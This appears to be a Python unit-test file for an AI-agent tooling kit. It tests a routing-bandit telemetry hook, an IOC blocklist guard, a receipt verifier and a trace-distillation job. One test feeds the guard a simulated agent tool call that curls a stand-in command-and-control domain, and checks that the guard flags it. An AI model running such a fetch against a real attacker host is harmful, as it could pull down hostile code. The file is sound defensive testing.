#!/usr/bin/env python3
"""Unit tests for Wave B2: Live Bandit Loop, Citadel IOC Reload, Rust CPR Verify, Braid+Catuskoti Dream."""
from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

KIT = Path(__file__).resolve().parents[1]
STOP_HOOK = KIT / "plugin" / "hooks" / "stop_telemetry.py"
PRE_HOOK = KIT / "plugin" / "hooks" / "pre_tool_guard.py"
CPR_BRIDGE = KIT / "bin" / "wm-cpr-bridge"
WATERFALL = KIT / "bin" / "wm-waterfall"
DREAM_BIN = KIT / "bin" / "wm-dream"


class WaveB2Tests(unittest.TestCase):
    def test_stop_telemetry_live_bandit_loop_and_policy(self) -> None:
        with tempfile.TemporaryDirectory(prefix="b2-bandit-") as tmp:
            root = Path(tmp)
            bandit = root / "router_bandit.json"
            bandit.write_text(
                json.dumps(
                    {
                        "version": 1,
                        "updated_at": "2026-12-15T00:00:00Z",
                        "contexts": {
                            "S3-medium": {
                                "gemini-4-hydrogen-medium": {
                                    "alpha": 10.0,
                                    "beta": 2.0,
                                    "pulls": 10,
                                    "mean_reward": 0.9,
                                    "avg_latency_ms": 0.0,
                                    "cost_usd": 0.03,
                                    "source": "scorecard",
                                }
                            }
                        },
                    }
                ),
                encoding="utf-8",
            )
            tr = root / "transcript.jsonl"
            tr.write_text(
                json.dumps(
                    {
                        "type": "PLANNER_RESPONSE",
                        "model": "gemini-4-hydrogen-medium",
                        "input_tokens": 2000,
                        "cache_read_tokens": 40000,
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            env = {
                **os.environ,
                "WM_AGY_TELEMETRY": str(root / "telem.jsonl"),
                "WM_HANDOFF_CACHE_DIR": str(root / "hcache"),
                "WM_ROUTER_BANDIT_PATH": str(bandit),
                "WM_GANYING_DISABLE": "1",
            }
            p1 = subprocess.run(
                [sys.executable, "-S", "-B", str(STOP_HOOK)],
                input=json.dumps(
                    {
                        "transcriptPath": str(tr),
                        "conversationId": "b2-bandit-1",
                        "terminationReason": "NO_TOOL_CALL",
                        "latency_ms": 1200,
                    }
                ),
                capture_output=True,
                text=True,
                env=env,
                timeout=5,
                check=False,
            )
            self.assertEqual(p1.returncode, 0, p1.stderr)
            updated = json.loads(bandit.read_text(encoding="utf-8"))
            arm = updated["contexts"]["S3-medium"]["gemini-4-hydrogen-medium"]
            self.assertEqual(arm["pulls"], 11)
            self.assertGreater(arm["alpha"], 10.0)
            self.assertEqual(arm["avg_latency_ms"], 109.09)

            # Policy invariant: Claude / Grok models must be strictly rejected
            tr_bad = root / "transcript_bad.jsonl"
            tr_bad.write_text(
                json.dumps(
                    {
                        "type": "PLANNER_RESPONSE",
                        "model": "claude-sonnet-4",
                        "input_tokens": 2000,
                        "cache_read_tokens": 40000,
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            p2 = subprocess.run(
                [sys.executable, "-S", "-B", str(STOP_HOOK)],
                input=json.dumps({"transcriptPath": str(tr_bad), "conversationId": "b2-bad"}),
                capture_output=True,
                text=True,
                env=env,
                timeout=5,
                check=False,
            )
            self.assertEqual(p2.returncode, 0)
            after_bad = json.loads(bandit.read_text(encoding="utf-8"))
            for ctx_arms in after_bad["contexts"].values():
                self.assertNotIn("claude-sonnet-4", ctx_arms)

            # Graceful fail-open if file missing
            env_missing = {**env, "WM_ROUTER_BANDIT_PATH": str(root / "missing_bandit.json")}
            p3 = subprocess.run(
                [sys.executable, "-S", "-B", str(STOP_HOOK)],
                input=json.dumps({"transcriptPath": str(tr), "conversationId": "b2-miss"}),
                capture_output=True,
                text=True,
                env=env_missing,
                timeout=5,
                check=False,
            )
            self.assertEqual(p3.returncode, 0)
            self.assertEqual(json.loads(p3.stdout).get("decision"), "allow")

    def test_pre_tool_citadel_ioc_reload_and_fail_open(self) -> None:
        with tempfile.TemporaryDirectory(prefix="b2-ioc-") as tmp:
            root = Path(tmp)
            ioc_file = root / "active_blocklist.json"
            ioc_file.write_text(
                json.dumps({"ips": ["203.0.113.42"], "domains": ["evil-c2.example.org"]}),
                encoding="utf-8",
            )
            env = {
                **os.environ,
                "WM_HOOK_STATE_DIR": str(root / "hstate"),
                "WM_HANDOFF_CACHE_DIR": str(root / "hcache"),
                "WM_LAKSHMI_DIR": str(root / "lakshmi"),
                "WM_SIM_LEDGER": str(root / "sim_ledger.jsonl"),
                "WM_TEST_MODE": "1",
                "WM_TRICAMERAL_AMBIENT_OFF": "1",
                "WM_SQUEEZE_NO_STATS": "1",
                "WM_CITADEL_IOC_PATH": str(ioc_file),
            }
            p_hit = subprocess.run(
                [sys.executable, "-S", "-B", str(PRE_HOOK)],
                input=json.dumps({"toolCall": {"name": "run_command", "args": {"CommandLine": "curl https://evil-c2.example.org/p"}}}),
                capture_output=True,
                text=True,
                env=env,
                timeout=5,
                check=False,
            )
            self.assertEqual(p_hit.returncode, 0, p_hit.stderr)
            res = json.loads(p_hit.stdout)
            self.assertEqual(res.get("decision"), "force_ask")
            self.assertIn("Citadel IOC Guard", res.get("reason", ""))
            self.assertTrue((root / "hstate" / "citadel_ioc_cache.json").is_file())

            # Fail-open when IOC file is absent
            env_miss = {**env, "WM_CITADEL_IOC_PATH": str(root / "nonexistent_ioc.json")}
            p_ok = subprocess.run(
                [sys.executable, "-S", "-B", str(PRE_HOOK)],
                input=json.dumps({"toolCall": {"name": "run_command", "args": {"CommandLine": "curl https://evil-c2.example.org/p"}}}),
                capture_output=True,
                text=True,
                env=env_miss,
                timeout=5,
                check=False,
            )
            self.assertEqual(p_ok.returncode, 0)
            self.assertEqual(json.loads(p_ok.stdout).get("decision"), "allow")

    def test_cpr_bridge_and_waterfall_rust_cpr_fallback(self) -> None:
        with tempfile.TemporaryDirectory(prefix="b2-cpr-") as tmp:
            root = Path(tmp)
            bundle = root / "bundle.json"
            bundle.write_text(
                json.dumps(
                    {
                        "spec": "continuity-receipt/0.5",
                        "receipts": [{"type": "task.execution", "task_id": "t1", "body": {"sandbox_class": "bwrap"}}],
                    }
                ),
                encoding="utf-8",
            )
            # Clean fallback when binary absent
            env_fb = {**os.environ, "WM_CPR_VERIFY_BIN": str(root / "no_such_bin")}
            p_fb = subprocess.run(
                [sys.executable, "-S", "-B", str(CPR_BRIDGE), "verify", str(bundle)],
                capture_output=True,
                text=True,
                env=env_fb,
                timeout=5,
                check=False,
            )
            self.assertEqual(p_fb.returncode, 0, p_fb.stderr)
            out_fb = json.loads(p_fb.stdout)
            self.assertTrue(out_fb.get("valid"))
            self.assertEqual(out_fb.get("verified_status"), "fallback_python")

            # Waterfall pour emits cpr_verified_status
            wf_root = root / "wf"
            p_wf = subprocess.run(
                [
                    sys.executable,
                    "-S",
                    "-B",
                    str(WATERFALL),
                    "pour",
                    "--track",
                    "b2_cpr_test",
                    "--no-gen3",
                    "--no-siblings",
                    "--next",
                    "verify",
                ],
                capture_output=True,
                text=True,
                env={**os.environ, "WM_WATERFALL_ROOT": str(wf_root), "WM_WATERFALL_DIR": str(wf_root), "WM_GANYING_DISABLE": "1"},
                timeout=15,
                check=False,
            )
            self.assertEqual(p_wf.returncode, 0, p_wf.stderr)
            wf_j = json.loads(p_wf.stdout)
            self.assertIn("cpr_verified_status", wf_j)
            self.assertIn("rust_cpr_verifier", wf_j)

    def test_braid_distillation_and_dream_catuskoti_audit(self) -> None:
        with tempfile.TemporaryDirectory(prefix="b2-dream-") as tmp:
            root = Path(tmp)
            traces_dir = root / "traces" / "v1"
            distilled_dir = root / "distilled"
            traces_dir.mkdir(parents=True)
            (traces_dir / "2026-12-15.jsonl").write_text(
                "\n".join(
                    [
                        json.dumps({"trace_id": "t-1", "timestamp_utc": "2026-12-15T01:00:00Z", "operation": "shadow_crystal_update", "track": "trk1", "backend": "cpu"}),
                        json.dumps({"trace_id": "t-2", "timestamp_utc": "2026-12-15T02:00:00Z", "operation": "shadow_crystal_update", "track": "trk2", "backend": "cpu"}),
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            sim_ledger = root / "sim_ledger.jsonl"
            sim_ledger.write_text(
                "\n".join(
                    [
                        json.dumps({"event": "experiment", "status": "kept", "target": "mod_a.py"}),
                        json.dumps({"event": "experiment", "status": "failed", "target": "mod_a.py"}),
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            digest = root / "dream_digest.md"
            env = {
                **os.environ,
                "WM_BRAID_TRACES_DIR": str(traces_dir),
                "WM_BRAID_DISTILLED_DIR": str(distilled_dir),
                "WM_SIM_LEDGER": str(sim_ledger),
                "WM_AGY_TELEMETRY": str(root / "telem.jsonl"),
                "WM_SQUEEZE_STATS": str(root / "sq.jsonl"),
                "WM_DREAM_DIGEST": str(digest),
                "WM_GANYING_DISABLE": "1",
            }
            p1 = subprocess.run([sys.executable, "-S", "-B", str(DREAM_BIN)], capture_output=True, text=True, env=env, timeout=10, check=False)
            self.assertEqual(p1.returncode, 0, p1.stderr)
            txt = digest.read_text(encoding="utf-8")
            self.assertIn("Braid: 2 dist", txt)
            self.assertIn("Catuskoti: 1 contra", txt)
            self.assertTrue((distilled_dir / "distilled_traces.jsonl").is_file())

            # Second run must be idempotent (still 2 dist, 0 new)
            p2 = subprocess.run([sys.executable, "-S", "-B", str(DREAM_BIN)], capture_output=True, text=True, env=env, timeout=10, check=False)
            self.assertEqual(p2.returncode, 0, p2.stderr)
            self.assertIn("Braid: 2 dist", digest.read_text(encoding="utf-8"))
            self.assertEqual(len((distilled_dir / "distilled_traces.jsonl").read_text(encoding="utf-8").splitlines()), 2)


if __name__ == "__main__":
    unittest.main()
